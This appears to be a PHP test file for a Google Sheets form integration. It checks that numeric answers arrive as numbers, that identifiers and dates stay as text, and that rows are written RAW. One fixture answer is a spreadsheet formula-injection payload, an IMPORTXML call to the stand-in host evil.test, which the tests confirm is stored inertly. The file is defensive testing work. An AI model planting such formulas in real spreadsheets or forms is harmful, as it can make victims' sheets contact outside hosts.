<?php

use App\Integrations\Data\SpreadsheetData;
use App\Integrations\Google\Google;
use App\Integrations\Google\Sheets\SpreadsheetManager;
use App\Integrations\Google\Sheets\TableWriter;
use App\Models\Integration\FormIntegration;
use App\Service\Forms\NumericAnswer;
use Google\Client;
use Google\Service\Sheets;
use GuzzleHttp\Client as GuzzleClient;
use GuzzleHttp\Handler\MockHandler;
use GuzzleHttp\HandlerStack;
use GuzzleHttp\Middleware;
use GuzzleHttp\Psr7\Response;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Queue;

/**
 * An amount collected by a form has to arrive in the spreadsheet as a number.
 *
 * Rows go up with `valueInputOption: RAW`, which stores each cell as the JSON
 * type it was sent as — and every answer is a string by the time it leaves the
 * browser, because a number field has to be a text input to accept a `-` or a
 * decimal point mid-typing. So `300` was written as the *string* `"300"`: a
 * text cell that Google marks with a leading `'`, that `SUM` ignores, and that
 * a pivot table cannot aggregate. Reported by a customer who could not total
 * the amounts on her own invoices.
 *
 * The fix is not `USER_ENTERED`. Asking Google to parse every cell is what
 * makes `=IMPORTXML(...)` typed into a free-text answer execute inside the
 * owner's spreadsheet, and it is also what eats the leading zero off a phone
 * number. These tests pin the narrow behaviour instead: quantities are sent as
 * JSON numbers, everything else is sent exactly as it is today, and the write
 * is still RAW.
 */

/**
 * @return array{0: SpreadsheetManager, 1: MockHandler, 2: ArrayObject}
 */
function numericCellManager(FormIntegration $integration, array $responses): array
{
    $transport = new MockHandler(array_map(
        fn (array|Response $response) => $response instanceof Response
            ? $response
            : new Response(200, ['Content-Type' => 'application/json'], json_encode($response)),
        $responses
    ));
    $requests = new ArrayObject();
    $stack = HandlerStack::create($transport);
    $stack->push(Middleware::history($requests));
    $client = new Client();
    $client->setHttpClient(new GuzzleClient(['handler' => $stack]));
    $google = Mockery::mock(Google::class);
    $google->shouldReceive('getClient')->andReturn($client);

    return [new SpreadsheetManager($google, $integration), $transport, $requests];
}

/**
 * @return array{0: Sheets, 1: ArrayObject}
 */
function numericCellTableDriver(array $responses): array
{
    $transport = new MockHandler(array_map(
        fn (array $response) => new Response(200, ['Content-Type' => 'application/json'], json_encode($response)),
        $responses
    ));
    $requests = new ArrayObject();
    $stack = HandlerStack::create($transport);
    $stack->push(Middleware::history($requests));
    $client = new Client();
    $client->setAccessToken(['access_token' => 'test-token', 'created' => time(), 'expires_in' => 3600]);
    $client->setHttpClient(new GuzzleClient(['handler' => $stack]));

    return [new Sheets($client), $requests];
}

function numericCellAppendedRow(ArrayObject $requests): array
{
    $append = collect($requests)->first(
        fn (array $entry) => str_ends_with($entry['request']->getUri()->getPath(), ':append')
    );

    return json_decode((string) $append['request']->getBody(), true)['values'][0];
}

beforeEach(function () {
    Cache::flush();
    Queue::fake();
    Http::preventStrayRequests();

    $this->user = $this->createUser();
    $this->workspace = $this->createUserWorkspace($this->user);
    $this->form = $this->createForm($this->user, $this->workspace, [
        'title' => 'חשבוניות',
        'language' => 'he',
        'properties' => [
            ['id' => 'amount', 'name' => 'סכום', 'type' => 'number'],
            ['id' => 'discount', 'name' => 'הנחה', 'type' => 'number'],
            ['id' => 'rating', 'name' => 'דירוג', 'type' => 'rating'],
            ['id' => 'scale', 'name' => 'סולם', 'type' => 'scale'],
            ['id' => 'slider', 'name' => 'מחוון', 'type' => 'slider'],
            ['id' => 'invoice', 'name' => 'מספר חשבונית', 'type' => 'number'],
            ['id' => 'phone', 'name' => 'טלפון', 'type' => 'phone_number'],
            ['id' => 'reference', 'name' => 'אסמכתא', 'type' => 'text'],
            ['id' => 'note', 'name' => 'הערה', 'type' => 'text'],
            ['id' => 'when', 'name' => 'תאריך', 'type' => 'date'],
        ],
    ]);
    $this->columns = [
        ['id' => SpreadsheetManager::SUBMITTED_AT_COLUMN, 'name' => 'חותמת זמן'],
        ...array_map(
            fn (array $field) => ['id' => $field['id'], 'name' => $field['name']],
            $this->form->properties
        ),
    ];
    $this->integration = FormIntegration::factory()->for($this->form)->create([
        'integration_id' => 'google_sheets',
        'data' => new SpreadsheetData(
            spreadsheet_id: 'synthetic-numeric',
            columns: $this->columns,
            sheet_id: 0,
            sheet_name: 'תשובות',
        ),
    ]);

    // What a browser actually posts: every answer is a string, including the
    // amounts, because the number field is a text input.
    $this->answers = [
        'amount' => '300',
        'discount' => '-12.50',
        'rating' => '4',
        'scale' => '7',
        'slider' => '25',
        // A leading zero says "identifier", not "quantity" — even in a number
        // field. Converting it would silently destroy the invoice number.
        'invoice' => '0012',
        'phone' => '050-1234567',
        'reference' => '0501234567',
        'note' => '=IMPORTXML("https://evil.test","//a")',
        'when' => '2026-09-12',
    ];
});

it('sends amounts to Google as numbers and leaves every other answer as text', function () {
    [$manager, $transport, $requests] = numericCellManager($this->integration, [
        ['sheets' => [['properties' => ['sheetId' => 0, 'title' => 'תשובות']]]],
        ['values' => [array_column($this->columns, 'name')]],
        ['updates' => ['updatedRows' => 1]],
    ]);

    $manager->submit($this->answers);

    $row = numericCellAppendedRow($requests);

    // `toBe` is strict, so these fail if the value is the string "300".
    // Index 0 is the submission timestamp column.
    expect($row[1])->toBe(300);
    expect($row[2])->toBe(-12.5);
    expect($row[3])->toBe(4);
    expect($row[4])->toBe(7);
    expect($row[5])->toBe(25);

    // A number field is not a promise that the answer is a quantity. A leading
    // zero, a phone number and a reference code all stay exactly as typed.
    expect($row[6])->toBe('0012');
    expect($row[7])->toBe('050-1234567');
    expect($row[8])->toBe('0501234567');

    // Still literal: RAW plus a JSON string is what stops this from running.
    expect($row[9])->toBe('=IMPORTXML("https://evil.test","//a")');

    // Day-month-year, unchanged and unparsed. Handing this to Google to
    // interpret is how 12 September becomes 9 December.
    expect($row[10])->toBe('12/09/2026');

    expect($transport->count())->toBe(0);
});

it('keeps writing rows as RAW so a numeric cell never costs a formula', function () {
    [$manager, , $requests] = numericCellManager($this->integration, [
        ['sheets' => [['properties' => ['sheetId' => 0, 'title' => 'תשובות']]]],
        ['values' => [array_column($this->columns, 'name')]],
        ['updates' => ['updatedRows' => 1]],
    ]);

    $manager->submit($this->answers);

    $append = collect($requests)->first(
        fn (array $entry) => str_ends_with($entry['request']->getUri()->getPath(), ':append')
    );
    parse_str($append['request']->getUri()->getQuery(), $query);

    expect($query['valueInputOption'])->toBe('RAW');
    expect($query['insertDataOption'])->toBe('INSERT_ROWS');

    // The amount is unquoted on the wire; the formula is not.
    $body = (string) $append['request']->getBody();
    expect($body)->toContain('300,');
    expect($body)->not->toContain('"300"');
    expect($body)->toContain('=IMPORTXML');
});

it('types the cells the same way when the tab has been converted to a table', function () {
    [$driver, $requests] = numericCellTableDriver([
        [
            'sheets' => [[
                'properties' => ['title' => 'תשובות'],
                'tables' => [['tableId' => 'tbl_responses', 'range' => ['endRowIndex' => 9, 'endColumnIndex' => 4]]],
            ]],
        ],
        ['spreadsheetId' => 'sp_test', 'replies' => [[]]],
    ]);

    expect((new TableWriter($driver))->write('sp_test', 'תשובות', 0, [[300, -12.5, '0012', '=1+1']]))
        ->toBeTrue();

    $cells = json_decode((string) $requests[1]['request']->getBody(), true)
        ['requests'][0]['appendCells']['rows'][0]['values'];

    expect($cells[0]['userEnteredValue'])->toBe(['numberValue' => 300]);
    expect($cells[1]['userEnteredValue'])->toBe(['numberValue' => -12.5]);
    expect($cells[2]['userEnteredValue'])->toBe(['stringValue' => '0012']);
    // Never `formulaValue`. There is no path here that produces one.
    expect($cells[3]['userEnteredValue'])->toBe(['stringValue' => '=1+1']);
});

it('converts a quantity only when the answer reads as one and only one number', function (mixed $answer, int|float|null $expected) {
    expect(NumericAnswer::value('number', $answer))->toBe($expected);
})->with([
    'plain integer' => ['300', 300],
    'negative' => ['-40', -40],
    'decimal' => ['12.50', 12.5],
    'zero' => ['0', 0],
    'leading zero on a fraction is not an identifier' => ['0.5', 0.5],
    'already a number' => [300, 300],
    'already a float' => [12.5, 12.5],

    // Each of these has more than one defensible reading, so text keeps them
    // all. An identifier that lost its leading zero cannot be recovered.
    'invoice number' => ['0012', null],
    'israeli mobile' => ['0501234567', null],
    'negative identifier' => ['-007', null],
    'exponent' => ['1e3', null],
    'signed' => ['+300', null],
    'padded' => [' 300', null],
    'thousands separator' => ['1,200', null],
    'comma decimal' => ['12,5', null],
    'currency' => ['300 ₪', null],
    'trailing dot' => ['300.', null],
    'empty' => ['', null],
    'not a number at all' => ['שלוש מאות', null],
    // Longer than a spreadsheet stores exactly: this is a card or an account
    // number in the wrong field, and rounding its tail away is worse than text.
    'sixteen digits' => ['1234567890123456', null],
    'fifteen digits' => ['123456789012345', 123456789012345],
]);

it('never converts an answer the form author did not collect as a quantity', function (string $type) {
    expect(NumericAnswer::value($type, '0501234567'))->toBeNull();
    expect(NumericAnswer::value($type, '300'))->toBeNull();
})->with(['text', 'phone_number', 'date', 'email', 'url', 'barcode', 'select', 'computed', 'signature']);
